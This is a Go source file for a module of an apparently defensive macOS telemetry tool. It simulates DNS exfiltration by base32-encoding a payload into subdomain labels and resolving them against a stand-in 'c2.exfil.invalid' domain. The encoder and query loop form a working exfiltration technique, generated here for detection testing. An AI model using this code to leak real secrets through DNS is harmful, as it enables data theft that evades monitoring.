package network

import (
	"context"
	"encoding/base32"
	"fmt"
	"net"
	"strings"

	"github.com/0xv1n/macnoise/internal/output"
	"github.com/0xv1n/macnoise/pkg/module"
)

const (
	dnsLabelMax        = 63
	dnsNameMax         = 253
	defaultExfilDomain = "c2.exfil.invalid"
)

type netDNSExfil struct{}

func (n *netDNSExfil) Info() module.ModuleInfo {
	return module.ModuleInfo{
		Name:        "net_dns_exfil",
		EventTypes:  []string{"dns_exfil_query"},
		Description: "Encodes a payload into DNS subdomain labels and resolves each query to generate DNS exfiltration telemetry",
		Category:    module.CategoryNetwork,
		Tags:        []string{"dns", "exfiltration", "subdomain", "encoding"},
		Privileges:  module.PrivilegeNone,
		MITRE: []module.MITRE{
			{Technique: "T1048", SubTech: ".003", Name: "Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted Non-C2 Protocol"},
		},
		Author:   "0xv1n",
		MinMacOS: "12.0",
	}
}

func (n *netDNSExfil) ParamSpecs() []module.ParamSpec {
	return []module.ParamSpec{
		{
			Name:        "payload",
			Description: "String to exfiltrate via DNS subdomain encoding",
			Type:        module.ParamString,
			Sensitive:   true,
			Default:     "macnoise-exfil-test",
			Example:     "stolen-secret-data",
		},
		{
			Name:        "base_domain",
			Description: "Base domain appended to each query (use .invalid TLD for offline safety)",
			Type:        module.ParamString,
			Default:     defaultExfilDomain,
			Example:     "data.attacker.invalid",
		},
	}
}

func (n *netDNSExfil) CheckPrereqs(ctx context.Context, params module.Params) error {
	_, err := exfilQueries(
		params.String("payload", "macnoise-exfil-test"),
		params.String("base_domain", defaultExfilDomain),
		module.RunIDFromContext(ctx),
	)
	return err
}

func (n *netDNSExfil) ValidateParams(params module.Params) error {
	_, err := exfilQueries(
		params.String("payload", "macnoise-exfil-test"),
		params.String("base_domain", defaultExfilDomain),
		"",
	)
	return err
}

// encodeExfilPayload base32-encodes a payload and returns it lowercased
// with padding stripped. The resulting charset (a-z2-7) is DNS-safe.
func encodeExfilPayload(payload string) string {
	encoded := base32.StdEncoding.EncodeToString([]byte(payload))
	return strings.ToLower(strings.TrimRight(encoded, "="))
}

// chunkExfilLabels splits encoded into DNS labels of at most max chars.
func chunkExfilLabels(encoded string, max int) []string {
	var chunks []string
	for len(encoded) > 0 {
		end := max
		if end > len(encoded) {
			end = len(encoded)
		}
		chunks = append(chunks, encoded[:end])
		encoded = encoded[end:]
	}
	return chunks
}

// exfilQueries builds the DNS names for exfiltration. Each name is
// <chunk>.<seq>.<baseDomain>, or <chunk>.<seq>.<runID>.<baseDomain> when a
// run ID is set, so a consumer can correlate the queries back to the run
// (the run ID is a cleartext label, not part of the base32 payload). The
// chunk label is capped at dnsLabelMax and the total name at dnsNameMax.
func exfilQueries(payload, baseDomain, runID string) ([]string, error) {
	encoded := encodeExfilPayload(payload)
	chunks := chunkExfilLabels(encoded, dnsLabelMax)
	if len(chunks) == 0 {
		return nil, fmt.Errorf("DNS exfil payload produces no queries")
	}
	queries := make([]string, 0, len(chunks))
	for i, chunk := range chunks {
		name := fmt.Sprintf("%s.%d.%s", chunk, i, baseDomain)
		if runID != "" {
			name = fmt.Sprintf("%s.%d.%s.%s", chunk, i, runID, baseDomain)
		}
		if len(name) > dnsNameMax {
			return nil, fmt.Errorf("DNS exfil query %d exceeds DNS name max of %d bytes", i, dnsNameMax)
		}
		queries = append(queries, name)
	}
	return queries, nil
}

func (n *netDNSExfil) Generate(ctx context.Context, params module.Params, emit module.EventEmitter) error {
	payload := params.String("payload", "macnoise-exfil-test")
	baseDomain := params.String("base_domain", defaultExfilDomain)
	info := n.Info()

	queries, err := exfilQueries(payload, baseDomain, module.RunIDFromContext(ctx))
	if err != nil {
		return err
	}
	resolver := net.DefaultResolver
	for i, qname := range queries {
		select {
		case <-ctx.Done():
			return ctx.Err()
		default:
		}

		ev := output.NewEvent(info, "dns_exfil_query", module.OutcomeError, module.Network("", "", qname),
			fmt.Sprintf("exfil query %d/%d: %s", i+1, len(queries), qname))
		_, err := resolver.LookupHost(ctx, qname)
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if err != nil {
			ev.Message = fmt.Sprintf("exfil query %d/%d failed (telemetry generated): %s", i+1, len(queries), qname)
			ev = output.WithDetails(ev, map[string]any{
				"query":       qname,
				"chunk_index": i,
				"total":       len(queries),
				"base_domain": baseDomain,
			})
			ev = output.WithOutcome(ev, module.OutcomeDenied, err)
		} else {
			ev.Outcome = module.OutcomeExecuted
			ev.Message = fmt.Sprintf("exfil query %d/%d resolved: %s", i+1, len(queries), qname)
			ev = output.WithDetails(ev, map[string]any{
				"query":       qname,
				"chunk_index": i,
				"total":       len(queries),
				"base_domain": baseDomain,
			})
		}
		if err := emit(ev); err != nil {
			return err
		}
	}
	return nil
}

func (n *netDNSExfil) DryRun(params module.Params) []string {
	payload := params.String("payload", "macnoise-exfil-test")
	baseDomain := params.String("base_domain", defaultExfilDomain)
	queries, _ := exfilQueries(payload, baseDomain, "")
	steps := make([]string, len(queries))
	for i, q := range queries {
		steps[i] = fmt.Sprintf("DNS resolve: %s", q)
	}
	return steps
}

func (n *netDNSExfil) Cleanup(ctx context.Context) error { return nil }

func init() {
	module.Register(func() module.Generator { return &netDNSExfil{} })
}
